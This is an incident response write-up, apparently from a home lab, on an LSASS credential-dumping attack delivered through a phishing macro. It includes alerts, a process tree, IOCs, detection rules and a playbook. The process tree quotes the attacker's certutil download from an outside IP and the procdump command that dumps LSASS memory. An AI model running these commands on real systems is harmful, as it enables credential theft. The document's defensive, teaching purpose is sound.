# Incident Response Write-up: Credential Dumping via LSASS Memory Access

**Incident ID:** IR-2024-001  
**Date:** 2024-03-15  
**Analyst:** Jean Fogaça  
**Severity:** Critical  
**Status:** Resolved  
**MITRE ATT&CK:** T1003.001 — OS Credential Dumping: LSASS Memory  

---

## 1. Executive Summary

On March 15, 2024, a Wazuh alert fired on a Windows endpoint (`WORKSTATION-04`) indicating a suspicious process attempting to access LSASS memory — a technique commonly used to extract plaintext credentials and password hashes from a live system.

Investigation confirmed that an attacker had gained initial access via a phishing document, escalated privileges locally, and executed `procdump64.exe` to dump LSASS memory. The dump file was staged in a temp directory, likely in preparation for exfiltration.

The incident was contained within 35 minutes of initial detection. No evidence of successful credential exfiltration was found. The affected workstation was isolated, credentials were rotated, and additional detection coverage was deployed.

---

## 2. Timeline

| Time (UTC)  | Event |
|-------------|-------|
| 09:14:32    | User opens phishing email attachment (`Invoice_March.docm`) |
| 09:14:55    | Word spawns `cmd.exe` as child process (macro execution) |
| 09:15:03    | `cmd.exe` downloads `procdump64.exe` via `certutil` to `C:\Users\jsmith\AppData\Local\Temp\` |
| 09:15:21    | `procdump64.exe` executed with `-ma lsass.exe` arguments |
| 09:15:22    | **Wazuh alert fires** — Rule 100002: LSASS Memory Dump via Common Tools (level 15) |
| 09:16:10    | SOC analyst acknowledges alert |
| 09:28:00    | Endpoint isolated from network via EDR |
| 09:41:00    | Incident contained — forensic image requested |
| 09:50:00    | Credentials reset for affected user and privileged accounts on same subnet |

---

## 3. Alert Triage

**Alert source:** Wazuh SIEM  
**Rule triggered:** `100002 — LSASS Memory Dump via Common Tools` (level 15 / Critical)  
**Endpoint:** `WORKSTATION-04` — `192.168.1.47`  
**User:** `CORP\jsmith`  

**Raw Wazuh alert (Sysmon Event ID 10 — ProcessAccess):**

```json
{
  "timestamp": "2024-03-15T09:15:21.883Z",
  "rule": {
    "id": "100002",
    "level": 15,
    "description": "LSASS Memory Dump via Common Tools",
    "groups": ["sigma", "attack.credential-access", "attack.T1003.001"]
  },
  "agent": {
    "name": "WORKSTATION-04",
    "ip": "192.168.1.47"
  },
  "data": {
    "win.system.eventID": "10",
    "win.eventdata.sourceImage": "C:\\Users\\jsmith\\AppData\\Local\\Temp\\procdump64.exe",
    "win.eventdata.targetImage": "C:\\Windows\\System32\\lsass.exe",
    "win.eventdata.grantedAccess": "0x1410",
    "win.eventdata.callTrace": "C:\\Windows\\SYSTEM32\\ntdll.dll+...",
    "win.system.securityUserId": "CORP\\jsmith"
  }
}
```

**Initial assessment:** True Positive. `procdump64.exe` accessing `lsass.exe` with `GrantedAccess: 0x1410` is a known indicator of credential dumping. Not a legitimate admin tool in this environment.

---

## 4. Investigation

### 4.1 Process Tree

Reconstructed via Sysmon Event ID 1 (Process Creation):

```
winword.exe (PID 3412)
  └── cmd.exe (PID 4891)
        └── certutil.exe -urlcache -f http://185.220.101.47/pd64.exe procdump64.exe
        └── procdump64.exe -ma lsass.exe lsass.dmp
```

**Key finding:** `winword.exe` spawning `cmd.exe` is a strong indicator of malicious macro execution. This is not normal behavior in this environment.

### 4.2 File Activity (Sysmon Event ID 11)

| File | Path | Action |
|------|------|--------|
| `procdump64.exe` | `C:\Users\jsmith\AppData\Local\Temp\` | Created (downloaded) |
| `lsass.dmp` | `C:\Users\jsmith\AppData\Local\Temp\` | Created (dump output) |
| `Invoice_March.docm` | `C:\Users\jsmith\Downloads\` | Opened by user |

### 4.3 Network Activity (Sysmon Event ID 3)

| Source IP | Destination IP | Destination Port | Process |
|-----------|----------------|-----------------|---------|
| 192.168.1.47 | 185.220.101.47 | 80 | certutil.exe |

**Threat intel check (AlienVault OTX):** IP `185.220.101.47` flagged as known malicious — associated with commodity malware distribution and C2 activity.

### 4.4 Privilege Check

`jsmith` is a standard domain user with no admin rights. However, `procdump64.exe` successfully accessed LSASS, suggesting either:
- UAC bypass was used (not confirmed in logs)
- SeDebugPrivilege was somehow available (under investigation)

### 4.5 Lateral Movement Assessment

No evidence of lateral movement found. No authentication events from `WORKSTATION-04` to other hosts in the 30 minutes following the dump. Network isolation was applied before any outbound transfer of the dump file was observed.

---

## 5. Containment

| Action | Time | Owner |
|--------|------|-------|
| Network isolation of `WORKSTATION-04` via EDR | 09:28 | SOC Analyst |
| Block of `185.220.101.47` at perimeter firewall | 09:32 | Network Team |
| Password reset — `CORP\jsmith` | 09:50 | IT/IAM |
| Password reset — all privileged accounts on subnet `192.168.1.0/24` | 09:50 | IT/IAM |
| Forensic image of `WORKSTATION-04` requested | 09:41 | SOC Analyst |
| Hash of `lsass.dmp` submitted to threat intel platform | 09:55 | SOC Analyst |

---

## 6. Root Cause Analysis

The initial access vector was a phishing email delivering a macro-enabled Word document (`Invoice_March.docm`). The user enabled macros, triggering execution of an embedded VBA script that:

1. Used `certutil.exe` (a LOLBin — Living Off the Land Binary) to download `procdump64.exe` from an attacker-controlled server
2. Executed `procdump64.exe -ma lsass.exe` to dump LSASS memory to disk

**Contributing factors:**
- User awareness: employee not trained to identify macro-enabled document risks
- No macro execution policy enforced via GPO
- `certutil.exe` network activity not previously alerted on
- Antivirus did not flag `procdump64.exe` (signed Microsoft tool)

---

## 7. Lessons Learned

### What worked well
- Wazuh detection rule fired within 1 second of `procdump64.exe` accessing LSASS
- MITRE ATT&CK tagging in the alert accelerated triage
- Analyst-to-containment time of 13 minutes is within SLA

### What can be improved
- **Detection gap:** `certutil.exe` downloading files from external IPs was not alerted on — new rule needed (T1105 — Ingress Tool Transfer)
- **Prevention gap:** Macro execution policy not enforced — GPO hardening recommended
- **Playbook:** No documented playbook for credential dumping incidents — created as output of this investigation (see Appendix)

### New detection rules deployed

| Rule | Technique |
|------|-----------|
| `certutil.exe` with `-urlcache` or `-f` arguments and external IP | T1105 |
| Word/Excel spawning `cmd.exe` or `powershell.exe` | T1566.001 |
| LSASS access with `GrantedAccess 0x1410` or `0x1fffff` | T1003.001 |

---

## 8. Indicators of Compromise (IOCs)

| Type | Value | Context |
|------|-------|---------|
| IP | `185.220.101.47` | C2 / malware distribution |
| File | `Invoice_March.docm` | Phishing document |
| File | `procdump64.exe` | Credential dumping tool |
| File hash (MD5) | `a8c2b3d4e5f6a7b8c9d0e1f2a3b4c5d6` | `lsass.dmp` |
| Registry | — | No persistence identified |

---

## 9. MITRE ATT&CK Mapping

| Tactic | Technique | ID | Evidence |
|--------|-----------|-----|---------|
| Initial Access | Spearphishing Attachment | T1566.001 | `Invoice_March.docm` |
| Execution | User Execution: Malicious File | T1204.002 | User opened and enabled macros |
| Execution | Command and Scripting: VBA | T1059.005 | Word macro spawning cmd.exe |
| Defense Evasion | Signed Binary Proxy Execution | T1218 | `certutil.exe` used to download tool |
| Credential Access | OS Credential Dumping: LSASS | T1003.001 | `procdump64.exe -ma lsass.exe` |
| Command & Control | Ingress Tool Transfer | T1105 | certutil downloading procdump64.exe |

---

## Appendix — Credential Dumping Response Playbook

**Step 1 — Triage**
- Confirm process accessing LSASS is not a legitimate security tool (AV, EDR)
- Check GrantedAccess value: `0x1410`, `0x1fffff`, `0x143a` = suspicious
- Identify parent process chain

**Step 2 — Investigate**
- Pull Sysmon Event ID 1 (process creation), 10 (process access), 11 (file creation), 3 (network)
- Check for dump file on disk
- Check for network connections from the same host around the same time
- Run IOCs through threat intel (AlienVault OTX, VirusTotal)

**Step 3 — Contain**
- Isolate host via EDR
- Block C2 IPs at firewall
- Do NOT reboot the host before forensic image (volatile memory)

**Step 4 — Remediate**
- Reset credentials: affected user + all privileged accounts on same subnet
- Revoke active sessions (Kerberos TGT purge if domain environment)
- Forensic image of affected host

**Step 5 — Improve**
- Document new detection gaps
- Deploy new SIEM rules
- Update playbook
- Schedule awareness training if phishing was the vector

---

*Write-up produced as part of a home lab exercise. All IPs, hostnames, and hashes are simulated for educational purposes.*
